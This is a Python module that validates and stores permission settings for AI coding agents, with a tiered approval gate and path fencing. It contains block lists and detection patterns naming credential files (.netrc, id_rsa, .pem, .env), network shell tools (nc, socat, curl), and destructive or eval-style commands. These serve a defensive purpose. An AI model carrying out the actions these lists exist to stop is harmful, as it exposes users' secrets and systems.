"""WolfeDen permissions store, validation, merged worker settings, and refusal suggestions.

Stdlib-only module managing sanitized read/write access to:
  - Claude user settings: ~/.claude/settings.json
  - Claude project local settings: <cwd>/.claude/settings.local.json
  - Antigravity CLI user settings: ~/.gemini/antigravity-cli/settings.json

Never exposes `env`, `apiKeyHelper`, `hooks`, or secret fields in snapshots, never clobbers
unrelated or corrupted settings JSON files, and enforces protected `.env` / `staging.env`
deny guardrails.
"""

import datetime
import hashlib
import json
import os
import pathlib
import re
import shlex
import sys
import tempfile
import threading
import unicodedata
import urllib.parse
import uuid

CLAUDE_USER_SETTINGS_PATH = pathlib.Path.home() / ".claude" / "settings.json"
AGY_USER_SETTINGS_PATH = pathlib.Path.home() / ".gemini" / "antigravity-cli" / "settings.json"

PROTECTED_DENY_PATTERNS = ("Read(//**/.env)", "Read(//**/staging.env)")
GATE0_HOOK_FILENAME = "pretooluse-gate0.py"
VALID_SCOPES = ("user", "project")
VALID_TARGETS = ("claude", "agy")

ALLOWED_PERMISSION_MODES = ("acceptEdits", "auto", "plan", "manual", "dontAsk", "default")
CLAUDE_CLI_PERMISSION_MODES = ("acceptEdits", "auto", "plan", "manual", "dontAsk")

MAX_RULE_LEN = 500
MAX_DIR_LEN = 400

_PERMISSIONS_LOCK = threading.RLock()


def _load_zone_fence():
    """wp-3qi.5: load the sibling zone_fence helper by file path (best effort).

    Loaded by file path so this module always uses THIS checkout's helper. The
    helper is stdlib-only and sits next to this file; a failed load degrades to
    ``None`` and the Pup Zone C/D check fails closed (Tier 3) rather than open.
    """
    try:
        import importlib.util

        helper_path = pathlib.Path(__file__).resolve().parent / "zone_fence.py"
        spec = importlib.util.spec_from_file_location("wolfeden_zone_fence", helper_path)
        if spec is None or spec.loader is None:
            return None
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        return mod
    except Exception:
        return None


_zone_fence = _load_zone_fence()

# Matches .env, staging.env, *.env, .env.local, etc. inside paths, rules, or commands,
# without false-positiving on normal files like environment.py or test_env_vars.py.
_ENV_SECRET_RE = re.compile(
    r"(?:^|[/\\*(\"'\s,=:;|&<>`])(?:[^\s/\\*(\"',=:;|&<>()`]*\.env(?:\.[A-Za-z0-9_.-]+)?|\*\.env)(?:$|[/\\*)\"'\s,;:|&<>=`])",
    re.IGNORECASE,
)

# Matches wildcard/glob obfuscations targeting .env files (e.g. *env*, .en?, .e*v, *.env*).
_ENV_GLOB_SECRET_RE = re.compile(
    r"(?:^|[/\\*(\"'\s,=:;|&<>`])(?:\*+\.?env\*?|\.?env\*+|\.(?:e\*+v|e\?v|en[?*]|e[?*]+|\*+v|\?nv|\?n\?))(?:$|[/\\*)\"'\s,;:|&<>=\.`])",
    re.IGNORECASE,
)

# Matches well-known credential / private-key filenames as whole path segments.
_CREDENTIAL_SECRET_RE = re.compile(
    r"(?:^|[/\\*(\"'\s,=:;|&<>`])(?:\.?credentials(?:\.json)?|\.git-credentials|secrets\.json|runtime-tokens\.json|\.netrc|\.npmrc|id_rsa|id_ed25519|id_ecdsa|id_dsa|[^\s/\\*(\"',=:;|&<>()`]+\.(?:pem|p12|pfx|key))(?:$|[/\\*)\"'\s,;:|&<>=`])",
    re.IGNORECASE,
)

# Matches *.token dotfiles/paths (.token, auth.token, *.token) and *-token credential filenames
# (human-session-token, api-token, lan-hub-token.json, *-token, .service-token). Never matches
# CLI flags starting with '-' ('--token', '--auth-token') or underscore names (tokens.py,
# test_token.py, runtime_tokens.py).
_TOKEN_SECRET_RE = re.compile(
    r"(?:^|[/\\*(\"'\s,=:;|&<>`])(?:"
    r"\*+\.token(?:\.[A-Za-z0-9_.-]+)?"
    r"|(?:[^\s/\\*(\"',=:;|&<>()`-][^\s/\\*(\"',=:;|&<>()`]*)?\.token(?:\.[A-Za-z0-9_.-]+)?"
    r"|(?:[^\s/\\*(\"',=:;|&<>()`-][^\s/\\*(\"',=:;|&<>()`]*|\*+)-token(?:\.[A-Za-z0-9_.-]+)?"
    r")(?:$|[/\\*)\"'\s,;:|&<>=`])",
    re.IGNORECASE,
)

# Shell metacharacters that must never appear in --add-dir paths (cmd.exe / PowerShell / POSIX).
_UNSAFE_DIR_CHARS = frozenset('&|<>^%!"\'\u2018\u2019\u201a\u201b`;$()')

# Sensitive credential / config directories blocked from additionalDirectories and scope=project cwd.
_SENSITIVE_DIR_NAMES = frozenset({".ssh", ".aws", ".gnupg", ".kube", ".claude", ".gemini"})

# Blanket wildcards and bare tool names that should never be added as allow rules.
_BLANKET_WILDCARD_RE = re.compile(
    r"^(?:\*+|(?:Bash|PowerShell|Read|Edit|Write|Glob|Grep|MultiEdit|NotebookEdit|Skill|"
    r"command|run_command|read_file|write_file|edit_file|list_dir|find_by_name|grep_search)"
    r"(?:\s*\(\s*[/*?:\\\s]*\))?)$",
    re.IGNORECASE,
)

# Matches file-tool rules wrapping a root or global wildcard path (e.g. Read(**), Read(//**), Read(C:/**)).
_FILE_TOOL_CALL_RE = re.compile(
    r"^(?:Read|Edit|Write|Glob|Grep|MultiEdit|NotebookEdit|read_file|write_file|edit_file|list_dir|find_by_name|grep_search)\s*\((.*)\)$",
    re.IGNORECASE,
)
_SKILL_TOOL_CALL_RE = re.compile(r"^Skill\s*\((.*)\)$", re.IGNORECASE)
_ROOT_FILE_GLOB_RE = re.compile(
    r"^(?:~|/+|(?://)?[A-Za-z]:[/\\]*|//[A-Za-z]/+)?(?:\*+|[/\\]\*+)?[/\\]*$"
)

# Claude / harness tool-permission refusal phrasing (deliberately excludes generic OS/SSH/Python errors).
_DENIAL_PHRASES = (
    "requested permissions",
    "haven't granted",
    "hasn't granted",
    "outside of the allowed",
    "not in the allowed directories",
    "blocked by permission",
    "denied by permission",
    "permission to use",
    "tool permission",
    "user rejected",
    "user doesn't want to proceed",
    "waiting for permission",
    "auto-denied",
    "permission rule",
)

_OS_ERROR_INDICATORS = (
    "traceback (most recent call last)",
    "permissionerror",
    "[errno 13]",
    "(publickey)",
    "eacces",
    "cannot remove",
    "access is denied",
)

_FILE_TOOL_CANONICAL = {
    "read": "Read",
    "read_file": "Read",
    "edit": "Edit",
    "edit_file": "Edit",
    "multiedit": "Edit",
    "notebookedit": "Edit",
    "write": "Write",
    "write_file": "Write",
    "glob": "Glob",
    "find_by_name": "Glob",
    "grep": "Grep",
    "grep_search": "Grep",
    "list_dir": "Read",
}

_SHELL_TOOLS = {"bash", "powershell", "run_command"}

_UNSAFE_SHELL_META_RE = re.compile(r"[`<>]|\$\(|<\(|>\(|\r|\n")
_BENIGN_REDIRECT_RE = re.compile(r"(?:^|\s)(?:2?>\s*(?:/dev/null|nul)|2>&1)(?=\s|$)", re.IGNORECASE)
_SAFE_TOKEN_RE = re.compile(r"^[A-Za-z0-9._:@/+\\-]+$")
_WIN_EXPLICIT_PATH_RE = re.compile(r"^(?:[A-Za-z]:\\|\.\.?\\)")
_EXE_SUFFIX_RE = re.compile(r"\.(?:exe|cmd|bat|com|ps1)$", re.IGNORECASE)
_SAFE_SUBCMD_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,60}$")
_SAFE_SKILL_NAME_RE = re.compile(r"^[A-Za-z0-9](?:[A-Za-z0-9._:/-]{0,79}[A-Za-z0-9])?$")
_SKILL_MSG_RE = re.compile(
    r"(?:execute|run|use|invoke)\s+skill\s*:\s*(\S+)",
    re.IGNORECASE,
)
_RAW_SHELL_EXES = {
    "sh", "bash", "zsh", "fish", "dash", "ksh", "csh", "tcsh",
    "cmd", "powershell", "pwsh", "wsl",
    "source", ".", "eval", "exec", "iex", "invoke-expression",
}
_DESTRUCTIVE_CHAIN_EXES = {
    "rm", "rmdir", "rd", "ri", "del", "erase", "format", "mkfs", "dd",
    "sudo", "su", "doas", "pkexec", "runas", "chmod", "chown", "icacls", "takeown",
    "shutdown", "reboot", "diskpart", "reg", "taskkill", "stop-process",
    "remove-item", "clear-disk",
}
_CHAIN_WRAPPER_EXES = {
    "env", "command", "builtin", "nohup", "nice", "timeout", "xargs", "stdbuf", "time",
}
_CHAIN_PRELUDE_EXES = {"cd", "pushd"}
_WIN_PATH_RE = re.compile(r"(?:[A-Za-z]:[/\\][^\s\"'`<>|*?,\)]+)")
_POSIX_PATH_RE = re.compile(r"(?:(?<=[\s\"'`(])|^)(/(?:[A-Za-z0-9._-]+/)+[A-Za-z0-9._-]+)")
_BACKTICK_CMD_RE = re.compile(r"`([^`\r\n]{2,200})`")

# --- Track 1 M2: 3-Tier Delegated Permission Engine -------------------------------

PROJECT_PERMISSIONS_SCHEMA_VERSION = 1
MAX_PROJECT_PERMISSION_AUDIT = 500

_SAFE_PROJECT_ID_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$")

# --- wp-h9q.7: Gate 0 execution modes ------------------------------------------------
# ``autonomous_in_fence`` (the default) auto-approves any request that passes the hard
# Tier-3 red lines and stays inside the strict project/worktree path fence.
# ``strict_allowlist`` preserves the legacy preset/rule-based Tier 1/2 gating. Both
# modes always evaluate the Tier-3 red lines and the path fence first.
GATE0_MODE_AUTONOMOUS_IN_FENCE = "autonomous_in_fence"
GATE0_MODE_STRICT_ALLOWLIST = "strict_allowlist"
VALID_GATE0_MODES = (GATE0_MODE_AUTONOMOUS_IN_FENCE, GATE0_MODE_STRICT_ALLOWLIST)
DEFAULT_GATE0_MODE = GATE0_MODE_AUTONOMOUS_IN_FENCE

#: wp-h9q.7: subagent tool names that spawn untracked headless children — always Tier 3
#: (Standing Rule #8). ``howl`` is a tracked launcher and is intentionally not listed.
_UNTRACKED_SUBAGENT_TOOLS = frozenset({
    "agent", "task", "subagent", "invoke_subagent", "dispatch_agent", "run_subagent",
})
#: wp-h9q.7: headless agent CLIs that spawn untracked child sessions — Tier 3
#: (Standing Rule #8).
_UNTRACKED_AGENT_CLI_EXES = frozenset({"agy", "codex", "claude"})
#: wp-h9q.7: external / network / container CLIs that autonomous in-fence mode does not
#: auto-approve unless an explicit enabled preset (app-ops) or a project rule matches.
_EXTERNAL_NETWORK_EXES = frozenset({
    "curl", "wget", "iwr", "irm", "invoke-webrequest", "invoke-restmethod",
    "http", "https", "httpie", "xh",
    "ssh", "scp", "sftp", "ftp", "nc", "ncat", "netcat", "socat",
    "docker", "podman", "telnet",
    # wp-h9q.7 P2: database / hosted-platform / artifact CLIs reach outside the fence.
    "psql", "mysql", "mongosh", "redis-cli", "supabase", "vercel", "wrangler", "twine",
})
#: wp-h9q.7 P2: package managers whose ``publish`` subcommand pushes artifacts to a
#: registry — autonomous in-fence mode never auto-approves publishing.
_PACKAGE_PUBLISHING_EXES = frozenset({"npm", "pnpm", "yarn", "cargo", "uv", "poetry"})
#: wp-h9q.7: roles whose git usage must stay read-only under autonomous in-fence mode.
_PUP_ROLES = frozenset({"pup", "reviewer", "worker"})

#: Human-readable catalog of the Tier 1 project presets. All but ``app-ops``
#: are auto-detectable; ``app-ops`` is opt-in only (never auto-detected).
PROJECT_PERMISSION_PRESETS = {
    "git-readonly": {
        "label": "Git (read-only)",
        "description": "Read-only git inspection subcommands (status, diff, log, show, rev-parse, branch --show-current/--list) inside the project fence.",
        "samples": [
            "Bash(git status:*)",
            "Bash(git diff:*)",
            "Bash(git log:*)",
            "Bash(git show:*)",
            "Bash(git rev-parse:*)",
            "Bash(git branch --show-current:*)",
        ],
        "detect": [],
    },
    "git-local": {
        "label": "Git (local)",
        "description": "Read-only and local-commit git subcommands inside the project fence.",
        "samples": [
            "Bash(git status:*)",
            "Bash(git diff:*)",
            "Bash(git log:*)",
            "Bash(git add:*)",
            "Bash(git commit:*)",
            "Bash(git worktree:*)",
        ],
        "detect": [".git"],
    },
    "python-dev": {
        "label": "Python dev",
        "description": (
            "Test, lint and type-check Python inside the project fence, plus the bounded "
            "verification scripts scripts/source-index.py and .wolfepack-tmp/<name>.py scratch "
            "scripts (optional leading -B; every argument must resolve inside the fence). "
            "The indexer is equally allow-listed at its canonical installed-repo path so it "
            "runs from any project fence (targets must still resolve inside the caller's fence)."
        ),
        "samples": [
            "Bash(python -m unittest:*)",
            "Bash(python -m pytest:*)",
            "Bash(python -m ruff:*)",
            "Bash(pytest:*)",
            "Bash(ruff:*)",
            "Bash(mypy:*)",
            "Bash(python scripts/source-index.py:*)",
            "Bash(python .wolfepack-tmp/*.py:*)",
        ],
        "detect": ["requirements.txt", "pyproject.toml", "setup.py", "setup.cfg", "tox.ini"],
    },
    "web-deno-node": {
        "label": "Web / Deno / Node",
        "description": (
            "Deno, npm, vitest, tsc and biome test/build/lint tasks inside the project fence, "
            "plus syntax-only node --check validation of in-fence files (never -e/--eval, "
            "-p/--print, -r/--require, --import or --loader)."
        ),
        "samples": [
            "Bash(deno task:*)",
            "Bash(deno test:*)",
            "Bash(npm test:*)",
            "Bash(npx vitest:*)",
            "Bash(tsc:*)",
            "Bash(biome:*)",
            "Bash(node --check:*)",
        ],
        "detect": ["deno.json", "deno.jsonc", "package.json", "tsconfig.json"],
    },
    "go-dev": {
        "label": "Go dev",
        "description": "Go test, vet, build and list inside the project fence.",
        "samples": [
            "Bash(go test:*)",
            "Bash(go vet:*)",
            "Bash(go build:*)",
            "Bash(go list:*)",
        ],
        "detect": ["go.mod"],
    },
    "shell-inspect": {
        "label": "Shell inspect (read-only)",
        "description": "Read-only local inspection whose explicit paths resolve inside the project read fence.",
        "samples": [
            "Bash(ls:*)",
            "Bash(cat:*)",
            "Bash(grep:*)",
            "Bash(rg:*)",
            "Bash(find:*)",
            "Bash(where:*)",
        ],
        "detect": [],
    },
    "app-ops": {
        "label": "App / Ops Automation",
        "description": (
            "Headless ops allow-list: gh pr checks/view/list/merge (--match-head-commit only), "
            "safe git commands (no push to main, --force, or reset --hard), "
            "python scripts/{check,trainmerge,broadcast,opsapi}.py, read-only doctl apps commands, "
            "and curl GET to configured ops_health_hosts (/api/version) or Better Stack API."
        ),
        "samples": [
            "Bash(gh pr checks:*)",
            "Bash(gh pr view:*)",
            "Bash(gh pr list:*)",
            "Bash(gh pr merge --match-head-commit:*)",
            "Bash(python scripts/check.py:*)",
            "Bash(python scripts/trainmerge.py:*)",
            "Bash(python scripts/broadcast.py:*)",
            "Bash(python scripts/opsapi.py:*)",
            "Bash(doctl apps get:*)",
            "Bash(doctl apps list-deployments:*)",
            "Bash(doctl apps logs:*)",
            "Bash(curl https://acmeapp.example/api/version:*)",
        ],
        "detect": [],
    },
}

_VALID_PROJECT_PRESETS = frozenset(PROJECT_PERMISSION_PRESETS)

#: Presets that are never auto-detected from a project root; opt-in only.
OPT_IN_PROJECT_PRESETS = frozenset({"app-ops"})

#: Safe WolfeDen scratch / temp basenames and prefixes exempt from the project write fence.
_SCRATCH_DIR_NAMES = ("wolfeden-scratch", "wolfepack-scratch", "wolfepack-handoff")
_SCRATCH_FILE_PREFIXES = ("wolfeden-", "wolfepack-", "pup-brief")
_ANTIGRAVITY_SCRATCH_PARENT = (".gemini", "antigravity-cli", "brain")

_WRITE_FILE_TOOLS = frozenset(
    {"edit", "write", "multiedit", "notebookedit", "write_file", "edit_file"}
)
_WRITE_TOOL_PATH_KEYS = frozenset(
    {
        "file_path",
        "path",
        "targetfile",
        "target_file",
        "target_path",
        "absolutepath",
        "absolute_path",
        "notebook_path",
        "output_path",
        "destination",
        "source",
        "src",
        "dst",
        "old_path",
        "new_path",
        "paths",
        "files",
        "targets",
        "directory",
        "cwd",
    }
)


def _collect_write_tool_path_strings(tool_input, out, *, low_tool: str = "", depth: int = 0) -> None:
    """Collect ONLY path-like field values from a file-edit/write tool payload (wp-4y0.20).

    Excludes file body/content fields (``old_string``, ``new_string``, ``content``,
    ``new_source``, ``Replacement``, and ``edit_file``'s ``Target`` code snippet)
    so legitimate code/test edits mentioning strings like ``some-token`` or
    ``.env`` are not false-denied while actual secret file paths stay blocked.
    """
    if depth > 8 or tool_input is None:
        return
    if isinstance(tool_input, str):
        s = tool_input.strip()
        if s:
            out.append(s)
        return
    if isinstance(tool_input, (list, tuple, set)):
        for item in tool_input:
            _collect_write_tool_path_strings(item, out, low_tool=low_tool, depth=depth + 1)
        return
    if isinstance(tool_input, dict):
        for k, v in tool_input.items():
            kl = str(k or "").strip().lower()
            if kl in _WRITE_TOOL_PATH_KEYS or (kl == "target" and low_tool != "edit_file"):
                _collect_nested_strings(v, out, _depth=depth + 1)
            elif kl == "edits" and isinstance(v, (list, tuple)):
                for item in v:
                    if isinstance(item, dict):
                        _collect_write_tool_path_strings(
                            item, out, low_tool=low_tool, depth=depth + 1
                        )
_READ_FILE_TOOLS = frozenset(
    {"read", "glob", "grep", "read_file", "list_dir", "find_by_name", "grep_search"}
)
_SHELL_WRITE_REDIRECT_RE = re.compile(r"(?:^|\s)(?:>>?|2>>?)\s*(?P<path>[^\s&|;<>]+)")
_SHELL_WRITE_CMDLET_RE = re.compile(
    r"(?:^|[\s|;&])(?:set-content|add-content|out-file|tee-object|tee)\s+(?:-\w+\s+)*(?P<path>[^\s|;&]+)",
    re.IGNORECASE,
)
_SHELL_SUBSTITUTION_RE = re.compile(r"\$\(|`")
_RAW_SHELL_WRAPPER_RE = re.compile(
    r"(?:^|[\s|;&])(?:bash|sh|zsh|dash|ksh|csh|tcsh|cmd|powershell|pwsh|wsl|iex|invoke-expression|eval|exec)\s+(?:-[A-Za-z]+\s+)*",
    re.IGNORECASE,
)
_EVAL_TOKENS_RE = re.compile(r"(?:^|[\s|;&])(?:eval|iex|invoke-expression)\b", re.IGNORECASE)

_CLOUD_MUTATION_PATTERNS = (
    re.compile(r"(?:^|[\s|;&])doctl\s+\S*\s*(?:create|delete|destroy|update|deploy|apply|apps\s+update|rebuild)", re.IGNORECASE),
    re.compile(r"(?:^|[\s|;&])doctl\s+(?:apps|databases|droplets|kubernetes|k8s|load-balancers|volumes|domains)\s+(?:create|delete|destroy|update|deploy)", re.IGNORECASE),
    re.compile(r"(?:^|[\s|;&])aws\s+(?:s3\s+(?:rm|sync|cp|mv|mb|rb)|ec2\s+(?:terminate|stop|start|delete)|iam\s+\S|rds\s+(?:delete|modify)|cloudformation\s+(?:delete|update)|billing|ce\s+\S|organizations\s+\S)", re.IGNORECASE),
    re.compile(r"(?:^|[\s|;&])gcloud\s+\S*\s*(?:delete|deploy|create|update|set-iam-policy|add-iam-policy-binding|remove-iam-policy-binding|destroy)", re.IGNORECASE),
    re.compile(r"(?:^|[\s|;&])az\s+\S*\s*(?:delete|deployment|role\s+assignment|create|update)", re.IGNORECASE),
    re.compile(r"(?:^|[\s|;&])kubectl\s+(?:apply|delete|patch|scale|exec|replace|drain|cordon|edit|create)", re.IGNORECASE),
    re.compile(r"(?:^|[\s|;&])terraform\s+(?:apply|destroy|import|taint)", re.IGNORECASE),
    re.compile(r"(?:^|[\s|;&])(?:fly|flyctl)\s+(?:deploy|destroy|secrets|scale|vm\s+\S)", re.IGNORECASE),
    re.compile(r"(?:^|[\s|;&])heroku\s+\S*\s*(?:create|destroy|delete|ps:|config:|addons:|pipelines:|apps:)", re.IGNORECASE),
    re.compile(r"(?:^|[\s|;&])stripe\s+\S*\s*(?:create|delete|update|post|refund|capture|cancel)", re.IGNORECASE),
    re.compile(r"(?:^|[\s|;&])gh\s+(?:repo\s+delete|secret\s+(?:set|delete|remove)|pr\s+merge|release\s+(?:create|delete|edit)|api\s+[^\s]*\s*(?:-X|--method)\s*(?:POST|PUT|PATCH|DELETE))", re.IGNORECASE),
)

_GIT_READONLY_SUBCOMMANDS = frozenset(
    {
        "status", "diff", "log", "show", "rev-parse", "rev-list",
        "ls-files", "grep", "describe", "check-ignore",
    }
)
_GIT_READONLY_BRANCH_FLAGS = frozenset(
    {
        "--show-current", "--list", "-l", "-a", "--all",
        "-r", "--remotes", "-v", "-vv", "--verbose", "--no-color",
    }
)
_GIT_SAFE_SUBCOMMANDS = frozenset(
    {
        "status", "diff", "log", "branch", "show", "rev-parse", "add", "commit",
        "worktree", "ls-files", "grep", "describe", "tag", "check-ignore",
        "symbolic-ref", "fetch", "stash",
    }
)
_GIT_DANGEROUS_FLAGS_RE = re.compile(
    r"(?:^|\s)(?:-f|--force|--force-with-lease|--hard|-D|--delete|--all|--mirror)(?=\s|$)",
)
_GIT_DANGEROUS_SUBCOMMANDS = frozenset({"push", "reset", "clean", "rebase", "filter-branch", "gc"})

_PYTHON_MODULES = frozenset({"unittest", "pytest", "ruff", "mypy", "py_compile"})
# wp-h9q.7 P1-5: pythonw/pythonw3 are the same interpreter (windowed builds) — an
# inline ``-c`` / stdin / dangerous ``-m`` through them must not dodge the fence.
_PYTHON_EXES = frozenset({"python", "python3", "py", "pythonw", "pythonw3"})
_DIRECT_PYTHON_TOOLS = frozenset({"pytest", "ruff", "mypy"})
#: wp-4y0.51 security review (glm-pro a1679d, must-fix 1): modules whose trailing
#: arguments are tool arguments, never scripts Python executes — only for THESE
#: may the Tier-3 admin scan skip trailing ``admin.py`` positionals (remaining
#: tokens keep being scanned for a sneaky ``-m admin`` / ``-c ...admin...``).
#: Every other module (``runpy``, ``pdb``, ``trace``, ``doctest``, ``code``,
#: ``timeit``, ``cProfile``, an unknown ``foo``, ...) EXECUTES what it is handed,
#: so its trailing args stay under the ``admin.py`` / ``admin`` scan.
_PYTHON_SAFE_ARG_MODULES = frozenset({
    "ruff", "mypy", "pytest", "unittest", "flake8", "black", "isort",
    "pyright", "pylint", "coverage", "py_compile", "compileall",
    "json.tool", "pip",
})


def _python_module_is_admin(mod_name: str) -> bool:
    """True for ``admin`` itself and every ``admin.*`` submodule form (wp-4y0.51)."""
    m = str(mod_name or "").strip().lower()
    return (
        m == "admin"
        or m.endswith(".admin")
        or m.startswith("admin.")
        or ".admin." in m
    )

_DENO_SUBCOMMANDS = frozenset({"task", "test", "check", "lint", "fmt"})
_DENO_EXES = frozenset({"deno"})
_NODE_TEST_EXES = frozenset({"vitest", "tsc", "biome"})
_NPX_TEST_EXES = frozenset({"vitest", "tsc", "biome"})

_GO_SUBCOMMANDS = frozenset({"test", "vet", "build", "list", "version"})

_INSPECT_EXES = frozenset(
    {
        "ls", "dir", "pwd", "cat", "head", "tail", "wc", "grep", "rg", "find",
        "which", "where", "stat", "file", "tree", "echo",
        "get-childitem", "get-content", "select-string", "test-path",
        "resolve-path", "get-location",
    }
)

# ANSI escape sequences (7-bit/8-bit OSC & CSI, 3-byte intermediate ESC, and residual ESC/C1).
_ANSI_OSC_RE = re.compile(r"(?:\x1b\]|\x9d)[^\x07\x1b\x9c]*(?:\x07|\x1b\\|\x9c)", re.DOTALL)
_ANSI_CSI_RE = re.compile(r"(?:\x1b\[|\x9b)[0-?]*[ -/]*[@-~]")
_ANSI_ESC_RE = re.compile(r"\x1b(?:[ -/]+[0-~]|[@-Z\\-_]|[0-?])?|\x9b|\x9d|\x9c")


def strip_ansi(text) -> str:
    """Remove 7-bit/8-bit ANSI CSI, OSC, intermediate ESC, and residual control sequences from text."""
    if text is None:
        return ""
    s = text if isinstance(text, str) else str(text)
    if "\x1b" not in s and "\x9b" not in s and "\x9d" not in s:
        return s
    s = _ANSI_OSC_RE.sub("", s)
    s = _ANSI_CSI_RE.sub("", s)
    s = _ANSI_ESC_RE.sub("", s)
    return s


def normalize_claude_cli_permission_mode(mode) -> str:
    """Map API permission modes onto valid Claude CLI 2.1.x --permission-mode values."""
    cleaned = str(mode or "acceptEdits").strip()
    if not cleaned or cleaned == "default":
        return "acceptEdits"
    if cleaned in CLAUDE_CLI_PERMISSION_MODES:
        return cleaned
    return "acceptEdits"


def _has_control_chars(text: str) -> bool:
    for ch in text:
        code = ord(ch)
        if (
            code < 32
            or code == 127
            or (0x80 <= code <= 0x9F)
            or code in (0x2028, 0x2029)
            or unicodedata.category(ch) == "Cf"
        ):
            return True
    return False


def _strip_format_chars(text: str) -> str:
    return "".join(ch for ch in text if unicodedata.category(ch) != "Cf")


def _dir_dedupe_key(path_str: str) -> str:
    norm = str(path_str or "").replace("\\", "/").rstrip("/")
    return norm.lower() if os.name == "nt" else norm


def _is_filesystem_root(path_obj: pathlib.Path) -> bool:
    try:
        return path_obj == path_obj.parent
    except OSError:
        return True


def _is_sensitive_directory(path_obj: pathlib.Path) -> bool:
    """Return True if path_obj is a filesystem root, Path.home(), or sensitive credential dir/descendant.

    Legitimate repo worktrees under `<repo>/.claude/worktrees/<name>` (and their descendants)
    are allowed, while `~/.claude` (and all its descendants) and `<repo>/.claude` itself remain blocked.
    """
    try:
        resolved = path_obj.resolve()
    except OSError:
        return True
    if _is_filesystem_root(resolved):
        return True
    try:
        home_resolved = pathlib.Path.home().resolve()
        if resolved == home_resolved:
            return True
        home_claude = home_resolved / ".claude"
        if resolved == home_claude or home_claude in resolved.parents:
            return True
    except (OSError, RuntimeError):
        return True
    parts = [p.lower() for p in resolved.parts]
    for i, part in enumerate(parts):
        if part not in _SENSITIVE_DIR_NAMES:
            continue
        if (
            part == ".claude"
            and i >= 2
            and i + 2 < len(parts)
            and parts[i + 1] == "worktrees"
            and parts[i + 2]
            and parts[i + 2] not in _SENSITIVE_DIR_NAMES
        ):
            continue
        return True
    return False


def _is_blanket_or_root_rule(cleaned: str) -> bool:
    if _BLANKET_WILDCARD_RE.match(cleaned):
        return True
    m_file = _FILE_TOOL_CALL_RE.match(cleaned)
    if m_file:
        inner = m_file.group(1).strip()
        if not inner:
            return True
        norm_inner = inner.replace("\\", "/")
        if _ROOT_FILE_GLOB_RE.match(norm_inner):
            return True
    m_skill = _SKILL_TOOL_CALL_RE.match(cleaned)
    if m_skill:
        inner = m_skill.group(1).strip()
        if (
            not inner
            or ".." in inner
            or "*" in inner
            or "?" in inner
            or not _SAFE_SKILL_NAME_RE.match(inner)
        ):
            return True
    return False


def is_protected_secret_target(text) -> bool:
    """Return True if text references .env, staging.env, *.env, env globs, or known credential files."""
    if not isinstance(text, str) or not text.strip():
        return False
    cleaned = _strip_format_chars(text)
    return bool(
        _ENV_SECRET_RE.search(cleaned)
        or _ENV_GLOB_SECRET_RE.search(cleaned)
        or _CREDENTIAL_SECRET_RE.search(cleaned)
        or _TOKEN_SECRET_RE.search(cleaned)
    )


def validate_rule(rule, *, allow_protected: bool = False) -> str:
    """Validate and normalize a single allow-rule string."""
    if not isinstance(rule, str):
        raise ValueError("rule must be a string")
    if _has_control_chars(rule):
        raise ValueError("rule must not contain control characters or newlines")
    cleaned = rule.strip()
    if not cleaned:
        raise ValueError("rule must not be empty")
    if len(cleaned) > MAX_RULE_LEN:
        raise ValueError(f"rule exceeds maximum length of {MAX_RULE_LEN} characters")
    if cleaned.startswith("-"):
        raise ValueError("rule must not start with '-'")
    if not allow_protected:
        if _is_blanket_or_root_rule(cleaned):
            raise ValueError("blanket wildcard rules are not allowed")
        if is_protected_secret_target(cleaned):
            raise ValueError("rules targeting .env or protected secret files are not allowed")
    return cleaned


def validate_directory(directory, *, must_exist: bool = True) -> str:
    """Validate and normalize an additional directory path to forward slashes."""
    if not isinstance(directory, str):
        raise ValueError("directory must be a string")
    if _has_control_chars(directory):
        raise ValueError("directory must not contain control characters or newlines")
    cleaned = directory.strip()
    if not cleaned:
        raise ValueError("directory must not be empty")
    if len(cleaned) > MAX_DIR_LEN:
        raise ValueError(f"directory exceeds maximum length of {MAX_DIR_LEN} characters")
    if cleaned.startswith("-"):
        raise ValueError("directory must not start with '-'")
    if must_exist and any(ch in _UNSAFE_DIR_CHARS for ch in cleaned):
        raise ValueError("directory path contains unsafe shell characters")
    try:
        p = pathlib.Path(cleaned).expanduser()
        resolved = p.resolve() if must_exist else pathlib.Path(os.path.normpath(str(p)))
    except (OSError, ValueError) as exc:
        raise ValueError(f"invalid directory path: {exc}") from exc
    if must_exist:
        if not resolved.exists() or not resolved.is_dir():
            raise ValueError("directory does not exist")
        if _is_filesystem_root(resolved):
            raise ValueError("filesystem root directory cannot be added")
        if _is_sensitive_directory(resolved):
            raise ValueError("home or sensitive credential directories cannot be added")
    norm = str(resolved).replace("\\", "/").rstrip("/")
    if not norm:
        raise ValueError("invalid directory path")
    if must_exist:
        if any(ch in _UNSAFE_DIR_CHARS for ch in norm):
            raise ValueError("directory path contains unsafe shell characters")
        if is_protected_secret_target(norm):
            raise ValueError("protected secret paths are not allowed")
    return norm


def _resolve_scope_and_paths(scope="user", cwd=None, user_path=None, agy_path=None):
    scope_clean = str(scope if scope is not None else "user").strip().lower() or "user"
    if scope_clean not in VALID_SCOPES:
        raise ValueError("invalid scope; expected 'user' or 'project'")

    resolved_cwd = ""
    if cwd is not None and str(cwd).strip() != "":
        if not isinstance(cwd, str) or _has_control_chars(cwd):
            raise ValueError("invalid cwd")
        cwd_clean = cwd.strip()
        if cwd_clean.startswith("-") or len(cwd_clean) > MAX_DIR_LEN:
            raise ValueError("invalid cwd")
        try:
            cwd_path = pathlib.Path(cwd_clean).expanduser().resolve()
        except (OSError, ValueError) as exc:
            if scope_clean == "project":
                raise ValueError(f"invalid cwd: {exc}") from exc
            cwd_path = None
        if cwd_path is not None and cwd_path.exists() and cwd_path.is_dir():
            if scope_clean == "project" and _is_sensitive_directory(cwd_path):
                raise ValueError("cwd cannot be a filesystem root, home directory, or sensitive credential directory")
            resolved_cwd = str(cwd_path)
        elif scope_clean == "project":
            raise ValueError("cwd must be an existing directory")

    if scope_clean == "project":
        if not resolved_cwd:
            raise ValueError("cwd is required when scope is 'project'")
        claude_path = pathlib.Path(resolved_cwd) / ".claude" / "settings.local.json"
    else:
        claude_path = pathlib.Path(user_path) if user_path is not None else CLAUDE_USER_SETTINGS_PATH

    agy_settings_path = pathlib.Path(agy_path) if agy_path is not None else AGY_USER_SETTINGS_PATH
    return scope_clean, resolved_cwd, claude_path, agy_settings_path


def _read_json_dict(path: pathlib.Path) -> tuple[dict, bool]:
    """Read a JSON object from disk strictly; raise ValueError on corrupted JSON."""
